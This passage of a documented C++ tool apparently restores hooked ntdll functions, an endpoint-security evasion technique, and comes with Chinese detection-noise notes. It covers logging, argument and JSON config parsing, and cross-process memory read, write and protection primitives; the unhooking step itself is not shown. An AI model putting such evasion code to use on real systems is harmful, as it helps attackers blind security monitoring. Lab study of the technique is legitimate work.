    uint32_t verifyRounds = 3, roundDelayMs = 500;
};
// RuntimeConfig：四层合并并通过格式/枚举校验后的最终运行配置。
struct RuntimeConfig {
    std::string functionList, cleanSource, logLevel;
    uint32_t targetPid = 0, verifyRounds = 3, roundDelayMs = 500;
    bool selftest = false;
};
```
条件：见卡头前提；本段只含编译期声明与常量，不调用任何系统 API；`_WIN32_WINNT` 等宏在包含 `<windows.h>` 之前定义。
检测/噪声：无独立行为，随主流程触发；本段不产生进程、文件、模块或内存保护事件。

### 2. JSON Lines 日志、编码辅助与错误对象构造

本段实现 `levelOf`、JSON 字符串转义 `jsonEscape`、UTC 毫秒时间戳 `utcNow`、D02 格式日志 `emitLog`（固定字段 + 可选 `err`/`bytes`/`duration_ms`，不新增字段）、`toWide`/`winErr`/`ntStatusText` 与统一错误构造 `makeWin32Error`/`makeNtError`。日志写入失败只丢弃该条日志，不覆盖业务退出码。

本段提供后续所有日志与受控错误的公共输出格式。
```cpp
// ntdll逐函数脱钩恢复.cpp 第 2/14 段：JSON Lines 日志、编码辅助与错误对象构造
// levelOf：把 DEBUG/INFO/WARN/ERROR 映射为 0–3 阈值；输入非枚举返回 -1，由调用方归 E_ARG。
int levelOf(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return 0;
    if (!std::strcmp(s, "INFO")) return 1;
    if (!std::strcmp(s, "WARN")) return 2;
    if (!std::strcmp(s, "ERROR")) return 3;
    return -1;
}
// jsonEscape：按 RFC 8259 转义引号、反斜杠与 C0 控制字符；UTF-8 多字节原样保留，无失败分支。
std::string jsonEscape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c >= 0x20) out += static_cast<char>(c);
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
    }
    return out;
}
// utcNow：生成带 Z 的 RFC 3339 UTC 毫秒时间戳；系统时钟读取无失败分支。
std::string utcNow() {
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
                  std::chrono::system_clock::now().time_since_epoch()).count();
    std::time_t sec = static_cast<std::time_t>(ms / 1000);
    std::tm utc{}; gmtime_s(&utc, &sec);
    char b[40];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
                  utc.tm_hour, utc.tm_min, utc.tm_sec, static_cast<long long>(ms % 1000));
    return b;
}
// emitLog：向 stderr 写一条 D02 JSON Lines；低于阈值直接丢弃，msg/err 截断到 256 字节，写失败不改退出码。
void emitLog(int lvl, const char* levelName, const char* event, int rc,
             const std::string& msg, const std::string& err = "",
             long long bytes = -1, long long durationMs = -1) {
    if (lvl < g_logLevel) return;
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + levelName +
        "\",\"component\":\"ntdllunhook\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jsonEscape(msg.substr(0, 256)) + "\"";
    // 可选字段仅在非空/非负时出现，不写 null 占位
    if (!err.empty()) line += ",\"err\":\"" + jsonEscape(err.substr(0, 256)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (durationMs >= 0) line += ",\"duration_ms\":" + std::to_string(durationMs);
    std::fprintf(stderr, "%s\n", (line + "}").c_str());
    std::fflush(stderr);
}
// toWide：把命令行/环境变量窄字符串转 UTF-16；优先 UTF-8，失败退回系统 ANSI 代码页；失败返回空串。
std::wstring toWide(const std::string& s) {
    if (s.empty()) return {};
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), -1, nullptr, 0);
    UINT cp = CP_UTF8; DWORD flags = MB_ERR_INVALID_CHARS;
    if (n <= 0) { cp = CP_ACP; flags = 0; n = MultiByteToWideChar(cp, flags, s.c_str(), -1, nullptr, 0); }
    if (n <= 0) return {};
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(cp, flags, s.c_str(), -1, &w[0], n);
    w.resize(static_cast<size_t>(n - 1));
    return w;
}
// winErr：把 Win32 错误码格式化为纯十进制文本，避免本地化 FormatMessage 文本差异。
std::string winErr(DWORD e) {
    return "win32=" + std::to_string(static_cast<unsigned long>(e));
}
// ntStatusText：把 NTSTATUS 格式化为 0x 开头的八位十六进制，便于对照原生状态码。
std::string ntStatusText(LONG st) {
    char b[24]; std::snprintf(b, sizeof(b), "ntstatus=0x%08lX", static_cast<unsigned long>(st));
    return b;
}
// makeWin32Error：把 Win32 错误码映射为 D02 卡级 CardError；权限拒绝 4，文件不存在 1，其余 2。
CardError makeWin32Error(DWORD e, const std::string& what) {
    if (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS)
        return CardError(4, "E_PERM", what + " denied (" + winErr(e) + ")");
    if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND)
        return CardError(1, "E_NOT_FOUND", what + " not found (" + winErr(e) + ")");
    return CardError(2, "E_INTERNAL", what + " failed (" + winErr(e) + ")");
}
// makeNtError：把 NTSTATUS 映射为卡级 CardError；0xC0000022 权限 4，名字/路径不存在 1，其余 2。
CardError makeNtError(LONG st, const std::string& what) {
    if (st == kStatusAccessDenied) return CardError(4, "E_PERM", what + " access denied");
    if (st == kStatusNameNotFound || st == kStatusPathNotFound)
        return CardError(1, "E_NOT_FOUND", what + " object not found");
    return CardError(2, "E_INTERNAL", what + " failed (" + ntStatusText(st) + ")");
}
```
条件：见卡头前提；本段只向 `stderr` 写自产日志，不打开日志文件；`g_logLevel` 在配置合并完成后才按最终值过滤。
检测/噪声：`stderr` 若由调用方重定向为文件，文件创建与写入归属 shell/调用方进程；本段自身不产生目标进程或系统事件。

### 3. 数值解析、名单格式校验与命令行解析

本段提供防溢出的 `parseU32`、严格标识符字符判定与 `validFunctionList`（支持 `"*"` 或逗号分隔导出名，拒绝空项、连续逗号、连字符等非法标识符），并实现 `usage` 与 `parseArgs`。命令行只记录原始字符串和来源标记，跨层统一校验放在第 5 段 `loadConfig`。

本段负责把 `argv` 转成 `Options`，非法参数一律抛 `CardError(1, "E_ARG", ...)`。
```cpp
// ntdll逐函数脱钩恢复.cpp 第 3/14 段：数值解析、名单格式校验与命令行解析
// parseU32：解析纯十进制无符号 32 位整数并防乘法溢出；空串、非数字或超 UINT32_MAX 返回 false。
bool parseU32(const std::string& s, uint32_t& out) {
    if (s.empty()) return false;
    uint64_t v = 0;
    for (char c : s) {
        if (c < '0' || c > '9') return false;
        v = v * 10 + static_cast<uint64_t>(c - '0');
        if (v > 0xFFFFFFFFULL) return false;
    }
    out = static_cast<uint32_t>(v);
    return true;
}
// isIdentStart / isIdentChar：限定 C 标识符 ASCII 字符集，避免 isalpha 随 locale 变化放入高位字节。
bool isIdentStart(char c) { return (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || c == '_'; }
bool isIdentChar(char c) { return isIdentStart(c) || (c >= '0' && c <= '9'); }
// validFunctionList：校验 "*" 或逗号分隔导出名列表；通过时把名字列表写入 itemsOut（可为空指针）。
bool validFunctionList(const std::string& s, std::vector<std::string>* itemsOut) {
    if (itemsOut) itemsOut->clear();
    if (s == "*") { if (itemsOut) itemsOut->push_back("*"); return true; }
    if (s.empty() || s.size() > kMaxListChars) return false;
    std::vector<std::string> items;
    size_t start = 0;
    for (;;) {
        size_t comma = s.find(',', start);
        std::string item = comma == std::string::npos ? s.substr(start) : s.substr(start, comma - start);
        if (item.empty() || item.size() > kMaxNameChars || !isIdentStart(item[0])) return false;
        for (char c : item) if (!isIdentChar(c)) return false;
        items.push_back(item);
        if (items.size() > kMaxListItems) return false;
        if (comma == std::string::npos) break;
        start = comma + 1;
    }
    if (itemsOut) *itemsOut = items;
    return true;
}
// usage：向 stdout 打印用法、四层优先级与只读自检说明；纯输出无失败分支。
void usage() {
    std::printf("ntdll per-function unhook restore (R-C2X-203, isolated lab use only)\n"
                "  --config <file>         JSON config (CLI > CSKF_* env > JSON > macro)\n"
                "  --log-level <L>         DEBUG|INFO|WARN|ERROR (default INFO)\n"
                "  --function-list <csv|*> export names or * (default *)\n"
                "  --clean-source <mode>   auto|known|file (default auto)\n"
                "  --target-pid <pid>      0=self, >0 requires --allow-cross-process\n"
                "  --allow-cross-process   confirm authorization for external target PID\n"
                "  --selftest              read-only compare + offline checks; no memory writes\n"
                "  --verify-rounds <n>     1..50 (default 3)\n"
                "  --round-delay-ms <ms>   0..10000 between rounds >=2 (default 500)\n"
                "  --help                  print this text and exit 0\n");
}
// parseArgs：扫描 argv 填充 Options；缺值、空值、数值越界或未知参数抛 E_ARG(1)，--help 仅置标志不退出进程。
Options parseArgs(int argc, char** argv) {
    Options o;
    for (int i = 1; i < argc; ++i) {
        std::string a(argv[i]);
        auto need = [&](const char* name) -> std::string {
            if (i + 1 >= argc || !argv[i + 1] || !*argv[i + 1])
                throw CardError(1, "E_ARG", std::string(name) + " requires a non-empty value");
            return argv[++i];
        };
        if (a == "--help") o.help = true;
        else if (a == "--selftest") o.selftest = true;
        else if (a == "--allow-cross-process") o.allowCrossProcess = true;
        else if (a == "--config") { o.configPath = need("--config"); o.explicitConfig = true; }
        else if (a == "--log-level") { o.logLevel = need("--log-level"); o.cliLogLevel = true; }
        else if (a == "--function-list") { o.functionList = need("--function-list"); o.cliFunctionList = true; }
        else if (a == "--clean-source") { o.cleanSource = need("--clean-source"); o.cliCleanSource = true; }
        else if (a == "--target-pid") { o.targetPid = need("--target-pid"); o.cliTargetPid = true; }
        else if (a == "--verify-rounds" || a == "--round-delay-ms") {
            std::string v = need(a.c_str()); uint32_t n = 0;
            uint32_t lo = a == "--verify-rounds" ? 1u : 0u, hi = a == "--verify-rounds" ? 50u : 10000u;
            if (!parseU32(v, n) || n < lo || n > hi) throw CardError(1, "E_ARG", a + " out of range");
            if (a == "--verify-rounds") o.verifyRounds = n; else o.roundDelayMs = n;
        } else throw CardError(1, "E_ARG", "unknown argument");
    }
    return o;
}
```
条件：见卡头前提；`parseArgs` 只读取 `argv` 并写局部 `Options`，不打开配置文件、不触碰进程内存。
检测/噪声：参数错误只产生后续 `fatal` JSONL 日志与退出码 1；本段无系统对象操作。

### 4. UTF-8 校验与严格 JSON 对象解析器

本段用 `validUtf8` 拒绝过长编码、代理区码点与超 U+10FFFF 序列，再用 `MiniJson` 递归下降解析器校验 RFC 8259 语法：拒绝 BOM（由第 5 段预检）、重复键（每一层对象独立检查）、超 64 层嵌套、尾随内容与非对象顶层，同时提取 `log_level`、`function_list`、`clean_source`（须字符串）与 `target_pid`（须非负整数 JSON 数字）及顶层未知键名。

本段把字段类型不符单独记入 `JsonData::badType`，使上层能区分 `E_JSON`（退出 3 语法层）与 `E_VERIFY`（退出 3 类型层）。
```cpp
// ntdll逐函数脱钩恢复.cpp 第 4/14 段：UTF-8 校验与严格 JSON 对象解析器
// validUtf8：按 RFC 3629 校验完整码点序列；输入字节串 s，返回布尔值，截断/过长/越界/代理区返回 false。
bool validUtf8(const std::string& s) {
    for (size_t i = 0; i < s.size();) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }  // ASCII 单字节直接前进
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 : (c & 0xF8) == 0xF0 ? 4 : 0;
        if (!n || i + n > s.size()) return false;  // 非法前导字节或尾部字节不足
        unsigned int cp = c & (0x7F >> n);
        for (size_t k = 1; k < n; ++k) {  // 校验并拼接 10xxxxxx 续字节有效载荷
            unsigned char d = static_cast<unsigned char>(s[i + k]); if ((d & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (d & 0x3F);
        }
        if ((n == 2 && cp < 0x80) || (n == 3 && cp < 0x800) || (n == 4 && cp < 0x10000) ||
            cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;  // 拒绝过长编码、代理区与超范围码点
        i += n;
    }
    return true;
}
// JsonData：从 JSON 层提取出的原始字段、存在标记、类型错误标记与顶层未知字段名列表。
struct JsonData {
    std::string level, functionList, cleanSource, targetPidRaw;
    bool hasLevel = false, hasFunctionList = false, hasCleanSource = false, hasTargetPid = false, badType = false;
    std::vector<std::string> unknownKeys;
};
// MiniJson：单遍严格 JSON 解析器；s 为外部文本引用（生命周期须覆盖解析），p 为游标，out 接收顶层字段。
struct MiniJson {
    const std::string& s; size_t p = 0; int depth = 0; JsonData& out;  // 输入文本、游标、嵌套深度与输出引用
    MiniJson(const std::string& t, JsonData& o) : s(t), out(o) {}
    // ws：跳过 JSON 允许的四类空白字符，不跨其他字符。
    void ws() { while (p < s.size() && (s[p] == ' ' || s[p] == '\t' || s[p] == '\r' || s[p] == '\n')) ++p; }
    // lit：匹配固定字面量 true/false/null，成功前移游标并返回 true。
    bool lit(const char* v) { size_t n = std::strlen(v); if (s.compare(p, n, v)) return false; p += n; return true; }
    // hex4：读取 4 位十六进制码元写入 outVal，字符不足或非十六进制返回 false。
    bool hex4(unsigned int& outVal) {
        if (p + 4 > s.size()) return false; outVal = 0;  // 剩余不足 4 字符拒绝并清零累加器
        for (int k = 0; k < 4; ++k) {  // 逐位累积 4 个十六进制半字节
            char c = s[p++];  // 取当前字符并前移游标
            int d = (c >= '0' && c <= '9') ? c - '0' : (c >= 'a' && c <= 'f') ? c - 'a' + 10 : (c >= 'A' && c <= 'F') ? c - 'A' + 10 : -1;
            if (d < 0) return false;
            outVal = (outVal << 4) | static_cast<unsigned int>(d);
        }
        return true;
    }
    // appendUtf8：把已排除代理区的码点编码成 1–4 字节 UTF-8 追加到 o。
    static void appendUtf8(std::string& o, unsigned int cp) {
        unsigned int n = cp <= 0x7F ? 1 : cp <= 0x7FF ? 2 : cp <= 0xFFFF ? 3 : 4;
        for (unsigned int k = 0; k < n; ++k) {  // k=0 写首字节前缀与高位，其余写 10xxxxxx 续字节
            unsigned char b = (k == 0) ? static_cast<unsigned char>((n == 1 ? 0 : (0xFF << (8 - n)) & 0xFF) | (cp >> (6 * (n - 1))))
                : static_cast<unsigned char>(0x80 | ((cp >> (6 * (n - 1 - k))) & 0x3F));
            o += static_cast<char>(b);
        }
    }
    // parseString：解析双引号字符串及转义、代理对到 outStr；控制字符/非法转义/孤立代理项返回 false。
    bool parseString(std::string& outStr) {
        if (p >= s.size() || s[p++] != '"') return false; outStr.clear();  // 消费起始双引号并清空输出
        while (p < s.size()) {
            unsigned char c = static_cast<unsigned char>(s[p++]);
            if (c == '"') return true;
            if (c < 0x20) return false;
            if (c != '\\') { outStr += static_cast<char>(c); continue; }
            if (p >= s.size()) return false; char e = s[p++];  // 取出反斜杠后的转义符
            if (e == '"' || e == '\\' || e == '/') outStr += e;
            else if (e == 'b') outStr += '\b'; else if (e == 'f') outStr += '\f';
            else if (e == 'n') outStr += '\n'; else if (e == 'r') outStr += '\r'; else if (e == 't') outStr += '\t';
            else if (e == 'u') {
                unsigned int cp = 0; if (!hex4(cp)) return false;
                if (cp >= 0xD800 && cp <= 0xDBFF) {  // 高代理项必须紧跟 \uDC00–\uDFFF 低代理项
                    if (p + 2 > s.size() || s[p] != '\\' || s[p + 1] != 'u') return false;
                    p += 2; unsigned int lo = 0;
                    if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                    cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;  // 拒绝孤立低代理项
                appendUtf8(outStr, cp);
            } else return false;
        }
        return false;
    }
    // digits：扫描连续十进制数字并返回位数，游标停在首个非数字字符处。
    size_t digits() { size_t b = p; while (p < s.size() && s[p] >= '0' && s[p] <= '9') ++p; return p - b; }
    // parseNumber：按 RFC 8259 校验数值词法并把原始词法文本写入 token，不直接转浮点以免精度丢失。
    bool parseNumber(std::string& token) {
        size_t start = p;
        if (p < s.size() && s[p] == '-') ++p;  // 可选负号
        if (p >= s.size()) return false;
        if (s[p] == '0') ++p;  // 前导零后不能紧跟更多整数位（尾随字符由外层分隔符拒绝）
        else if (!digits()) return false;  // 非零整数位必须以 1–9 开头且至少一位
        if (p < s.size() && s[p] == '.') { ++p; if (!digits()) return false; }  // 小数点至少一位数字
        if (p < s.size() && (s[p] == 'e' || s[p] == 'E')) {  // 指数允许可选正负号但至少一位数字
            ++p; if (p < s.size() && (s[p] == '+' || s[p] == '-')) ++p;
            if (!digits()) return false;
        }
        token = s.substr(start, p - start); return true;  // 保存原始词法供上层整数解析
    }
    // captureString：顶层已知字符串字段取值；值非字符串置 badType 但仍校验其 JSON 语法并跳过。
    bool captureString(std::string& dst, bool& hasFlag) {
        if (p < s.size() && s[p] == '"') { hasFlag = parseString(dst); return hasFlag; }
        out.badType = true; return parseValue(false);
    }
    // parseValue：递归校验任意 JSON 值；top 为 true 的对象为顶层配置，提取已知字段并记录未知键名。
    bool parseValue(bool top) {
        if (++depth > 64) { --depth; return false; }  // 嵌套深度上限 64，超限回退深度并拒绝
        ws(); bool ok = false;
        if (p < s.size()) {
            char c = s[p]; std::string tmp;
            if (c == '{') {
                ++p; ws(); std::vector<std::string> keys; ok = true;
                if (p < s.size() && s[p] == '}') ++p;
                else for (;;) {
                    std::string key, num;
                    ws(); if (!parseString(key) || std::find(keys.begin(), keys.end(), key) != keys.end()) { ok = false; break; }
                    keys.push_back(key); ws(); if (p >= s.size() || s[p++] != ':') { ok = false; break; }  // 消费键名、冒号并拒绝重复键
                    ws(); bool fieldOk = true;
                    if (!top) fieldOk = parseValue(false);
                    else if (key == "log_level") fieldOk = captureString(out.level, out.hasLevel);
                    else if (key == "function_list") fieldOk = captureString(out.functionList, out.hasFunctionList);
                    else if (key == "clean_source") fieldOk = captureString(out.cleanSource, out.hasCleanSource);
                    else if (key == "target_pid") {
                        if (p < s.size() && s[p] != '"') {
                            fieldOk = parseNumber(num);
                            if (fieldOk && (num[0] == '-' || num.find('.') != std::string::npos ||
                                            num.find('e') != std::string::npos || num.find('E') != std::string::npos)) {
                                out.badType = true;  // 负数或小数/指数形式不属于 uint32 JSON 整数类型
                            } else if (fieldOk) { out.hasTargetPid = true; out.targetPidRaw = num; }
                        } else { out.badType = true; fieldOk = parseValue(false); }
                    } else { out.unknownKeys.push_back(key); fieldOk = parseValue(false); }
                    if (!fieldOk) { ok = false; break; }
                    ws(); if (p >= s.size()) { ok = false; break; }
                    if (s[p] == ',') { ++p; continue; }
                    if (s[p] == '}') { ++p; break; } else { ok = false; break; }
                }
            } else if (c == '[') {
                ++p; ws(); ok = true;
                if (p < s.size() && s[p] == ']') ++p;
                else for (;;) {
                    if (!parseValue(false)) { ok = false; break; }
                    ws(); if (p >= s.size()) { ok = false; break; }
                    if (s[p] == ',') { ++p; continue; }
                    if (s[p] == ']') { ++p; break; } else { ok = false; break; }
                }
            } else if (c == '"') ok = parseString(tmp);
            else if (c == 't') ok = lit("true"); else if (c == 'f') ok = lit("false");
            else if (c == 'n') ok = lit("null"); else ok = parseNumber(tmp);  // 兜底按数值词法校验，不匹配即失败
        }
        --depth; return ok;
    }
    // parse：要求顶层为对象且解析结束后恰好到达文本末尾，尾随非空白内容判失败。
    bool parse() { ws(); if (p >= s.size() || s[p] != '{') return false; bool ok = parseValue(true); ws(); return ok && p == s.size(); }
};
```
条件：见卡头前提；输入文本须不超过 1 MiB 且不含 BOM（BOM 在 `loadJsonLayer` 中提前拒绝）；`MiniJson` 持有 `JsonData&` 引用，调用方须保证其生命周期长于解析过程。
检测/噪声：纯内存字符串处理，无文件、进程或内存保护事件；解析失败原因经上层归 `E_JSON`/`E_VERIFY`，不打印原始配置文本。

### 5. 配置文件读取与四层配置合并校验

本段按 D02 第 3.2 节读取可选配置文件（`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`），完成大小、目录、BOM 与 UTF-8 预检后交给 `MiniJson`；随后对 `function_list`、`clean_source`、`target_pid` 与 `log_level` 执行「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译默认宏」合并与最终约束校验，并更新 `g_logLevel`。

失败按来源分流到 `E_ARG`(1)、`E_NOT_FOUND`/`E_ARG`(1)、`E_PERM`(4)、`E_INTERNAL`(2)、`E_JSON`(3)、`E_VERIFY`(3)。
```cpp
// ntdll逐函数脱钩恢复.cpp 第 5/14 段：配置文件读取与四层配置合并校验
// loadJsonLayer：解析配置路径并读取 JSON 文件层；默认路径不存在返回 loaded=false，显式路径不存在抛 E_ARG(1)。
JsonData loadJsonLayer(const Options& o, bool& loaded) {
    const char* envCfg = std::getenv("CSKF_CONFIG");
    bool explicitCfg = o.explicitConfig || (envCfg && *envCfg);
    std::string cfgPath = !o.configPath.empty() ? o.configPath :
        (envCfg && *envCfg) ? envCfg : CSKF_CONFIG_DEFAULT;
    std::wstring wpath = toWide(cfgPath);
    loaded = false;
    if (wpath.empty() || wpath.size() > MAX_PATH) throw CardError(1, "E_ARG", "config path invalid");
    DWORD attr = GetFileAttributesW(wpath.c_str());
    if (attr != INVALID_FILE_ATTRIBUTES && (attr & FILE_ATTRIBUTE_DIRECTORY)) {
        if (explicitCfg) throw CardError(1, "E_ARG", "explicit config path is a directory");
        return JsonData{};
    }
    HANDLE h = CreateFileW(wpath.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) {
            if (explicitCfg) throw CardError(1, "E_ARG", "explicit config file not found");
            return JsonData{};  // 默认 ./cskf.json 不存在：按 D02 跳过 JSON 层
        }
        throw makeWin32Error(e, "open config");
    }
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart <= 0 || sz.QuadPart > static_cast<LONGLONG>(kMaxCfgBytes)) {
        CloseHandle(h); throw CardError(3, "E_JSON", "config size must be 1..1048576 bytes");
    }
    std::string text(static_cast<size_t>(sz.QuadPart), '\0');
    SIZE_T off = 0; bool readOk = true;
    while (off < text.size()) {
        DWORD got = 0; DWORD want = static_cast<DWORD>(std::min<SIZE_T>(text.size() - off, 65536));
        if (!ReadFile(h, text.data() + off, want, &got, nullptr) || got == 0) { readOk = false; break; }
        off += got;
    }
    DWORD readErr = GetLastError(); CloseHandle(h);
    if (!readOk || off != text.size()) throw makeWin32Error(readErr, "read config");
    // BOM 显式拒绝，保证 UTF-8 校验与 JSON 解析看到的是同一无 BOM 文本
    const std::string& t = text;
    if (t.size() >= 3 && static_cast<unsigned char>(t[0]) == 0xEF &&
        static_cast<unsigned char>(t[1]) == 0xBB && static_cast<unsigned char>(t[2]) == 0xBF)
        throw CardError(3, "E_JSON", "config contains UTF-8 BOM");
    if (!validUtf8(t)) throw CardError(3, "E_JSON", "config is not valid UTF-8");
    JsonData d; MiniJson parser(t, d);
    if (!parser.parse()) throw CardError(3, "E_JSON", "invalid or non-object JSON config");
    loaded = true;
    return d;
}
// mergeStr：按命令行显式值 > 非空 CSKF_* 环境变量 > JSON 已存在字符串 > 编译默认宏顺序取字符串。
std::string mergeStr(const std::string& cli, bool hasCli, const char* envName,
                     const std::string& js, bool hasJs, const char* macroDef) {
    const char* env = std::getenv(envName);
    if (hasCli) return cli;
    if (env && *env) return env;
    if (hasJs) return js;
    return macroDef;
}
// loadConfig：完成四层合并、类型/格式/枚举/授权开关校验，设置日志阈值并输出 config.loaded 摘要。
RuntimeConfig loadConfig(const Options& o) {
    bool loaded = false; JsonData d = loadJsonLayer(o, loaded);
    // 类型错误优先按 D02 归 E_VERIFY(3)，不进入字符串格式校验
    if (d.badType) throw CardError(3, "E_VERIFY", "JSON field type mismatch");
    RuntimeConfig r;
    r.functionList = mergeStr(o.functionList, o.cliFunctionList, "CSKF_FUNCTION_LIST",
                              d.functionList, d.hasFunctionList, CSKF_FUNCTION_LIST_DEFAULT);
    std::vector<std::string> listItems;
    if (!validFunctionList(r.functionList, &listItems)) throw CardError(1, "E_ARG", "function_list format invalid");
    std::string src = mergeStr(o.cleanSource, o.cliCleanSource, "CSKF_CLEAN_SOURCE",
                               d.cleanSource, d.hasCleanSource, CSKF_CLEAN_SOURCE_DEFAULT);
    for (char& c : src) c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
    if (src != "auto" && src != "known" && src != "file")
        throw CardError(1, "E_ARG", "clean_source must be auto, known or file");
    r.cleanSource = src;
    std::string rawPid;
    const char* envPid = std::getenv("CSKF_TARGET_PID");
    if (o.cliTargetPid) rawPid = o.targetPid;
    else if (envPid && *envPid) rawPid = envPid;
    else if (d.hasTargetPid) rawPid = d.targetPidRaw;
    else rawPid = std::to_string(CSKF_TARGET_PID_DEFAULT);
    if (!parseU32(rawPid, r.targetPid)) throw CardError(1, "E_ARG", "target_pid invalid or out of uint32 range");
    if (r.targetPid != 0 && r.targetPid != GetCurrentProcessId() && !o.allowCrossProcess)
        throw CardError(1, "E_ARG", "non-zero external target_pid requires --allow-cross-process");
    r.logLevel = mergeStr(o.logLevel, o.cliLogLevel, "CSKF_LOG_LEVEL",
                          d.level, d.hasLevel, CSKF_LOG_LEVEL_DEFAULT);
    int lvl = levelOf(r.logLevel.c_str());
    if (lvl < 0) throw CardError(1, "E_ARG", "log_level must be DEBUG, INFO, WARN or ERROR");
    g_logLevel = lvl;
    r.selftest = o.selftest; r.verifyRounds = o.verifyRounds; r.roundDelayMs = o.roundDelayMs;
    for (size_t i = 0; i < d.unknownKeys.size() && i < 16; ++i)
        emitLog(2, "WARN", "config.unknown_field", 0, "unknown JSON field ignored: " + d.unknownKeys[i]);
    emitLog(1, "INFO", "config.loaded", 0,
            "config loaded: source=" + r.cleanSource + " list=" +
            (r.functionList == "*" ? std::string("all") : std::to_string(listItems.size())) +
            " scope=" + (r.targetPid == 0 ? "self" : "remote") +
            " log_level=" + r.logLevel + " json=" + (loaded ? "1" : "0"));
    return r;
}
```
条件：见卡头前提；`CSKF_CONFIG` 非空即视为显式指定配置；读取配置文件只使用只读共享句柄并在所有分支关闭，不写配置文件。
检测/噪声：读取配置文件与 `GetFileAttributesW` 元数据查询可能被文件审计/ETW Kernel-File 记录；`config.loaded` 与 `config.unknown_field` 是程序自产 JSONL，不含字段值或完整路径。

### 6. 目标进程打开、模块定位与内存/保护原语

本段实现非拷贝的 RAII 句柄封装 `Target`（本进程用 `GetCurrentProcess()` 伪句柄不关闭，跨进程句柄析构自动 `CloseHandle`）、统一页查询/可读性检查（显式拒绝 `PAGE_NOACCESS` 与 `PAGE_GUARD`）、读取/写入/改保护原语与远端 `ntdll` Toolhelp 基址枚举。`openTarget` 按是否自检申请最小权限，并用 `IsWow64Process` 排除 32 位目标。

本段只建立进程与内存访问通道，尚不写入任何目标字节。
```cpp
// ntdll逐函数脱钩恢复.cpp 第 6/14 段：目标进程打开、模块定位与内存/保护原语
// Target：目标进程句柄与 ntdll 基址的 RAII 封装；不可拷贝，析构只关闭自己拥有的跨进程句柄。
struct Target {
    HANDLE process = GetCurrentProcess();
    bool isSelf = true;
    uint32_t pid = 0;
    uint64_t ntdllBase = 0;
    uint32_t ntdllSize = 0;
    ~Target() { if (process && process != GetCurrentProcess()) CloseHandle(process); }
    Target() = default;
    Target(const Target&) = delete;
    Target& operator=(const Target&) = delete;
};
// queryMem：查询目标进程 addr 处的 VAD/MEMORY_BASIC_INFORMATION；返回查询是否成功。
bool queryMem(const Target& t, uint64_t addr, MEMORY_BASIC_INFORMATION& mbi) {
    SIZE_T got = t.isSelf ? VirtualQuery(reinterpret_cast<LPCVOID>(addr), &mbi, sizeof(mbi))
                          : VirtualQueryEx(t.process, reinterpret_cast<LPCVOID>(addr), &mbi, sizeof(mbi));
    return got == sizeof(mbi);
}
// isRangeReadable：逐区确认 [addr, addr+len) 已提交且不含 PAGE_NOACCESS/PAGE_GUARD；guard 页直接拒绝而不触发异常。
bool isRangeReadable(const Target& t, uint64_t addr, SIZE_T len) {
    if (!len) return true;
    uint64_t cur = addr, end = addr + len;
    if (end < addr) return false;
    while (cur < end) {
        MEMORY_BASIC_INFORMATION mbi{};
        if (!queryMem(t, cur, mbi)) return false;
        if (mbi.State != MEM_COMMIT || (mbi.Protect & (PAGE_NOACCESS | PAGE_GUARD))) return false;
        uint64_t regionEnd = reinterpret_cast<uint64_t>(mbi.BaseAddress) + mbi.RegionSize;
        if (regionEnd <= cur) return false;
        cur = regionEnd;
    }
    return true;
}
// readBytes：从目标进程读 n 字节到本地 dst；本进程先过 isRangeReadable 再 memcpy，跨进程用 ReadProcessMemory，失败抛 CardError。
void readBytes(const Target& t, uint64_t addr, void* dst, SIZE_T n) {
    if (!n) return;
    if (t.isSelf) {
        if (!isRangeReadable(t, addr, n)) throw CardError(3, "E_VERIFY", "target bytes unreadable or guarded");
        std::memcpy(dst, reinterpret_cast<const void*>(addr), n);
        return;
    }
    SIZE_T got = 0;
    if (!ReadProcessMemory(t.process, reinterpret_cast<const void*>(addr), dst, n, &got) || got != n) {
        DWORD e = GetLastError();
        throw makeWin32Error(e, "ReadProcessMemory");
    }
}
// writeBytes：向目标写 n 字节；本进程用 memcpy，跨进程用 WriteProcessMemory；返回成功与否而不抛出，供回滚逻辑接管。
bool writeBytes(const Target& t, uint64_t addr, const void* src, SIZE_T n) {
    if (!n) return true;
    if (t.isSelf) { std::memcpy(reinterpret_cast<void*>(addr), src, n); return true; }
    SIZE_T written = 0;
    return WriteProcessMemory(t.process, reinterpret_cast<void*>(addr), src, n, &written) != FALSE && written == n;
}
// protectPages：把目标页区域设为 prot 并输出旧保护；本进程 VirtualProtect，跨进程 VirtualProtectEx；失败返回 false。
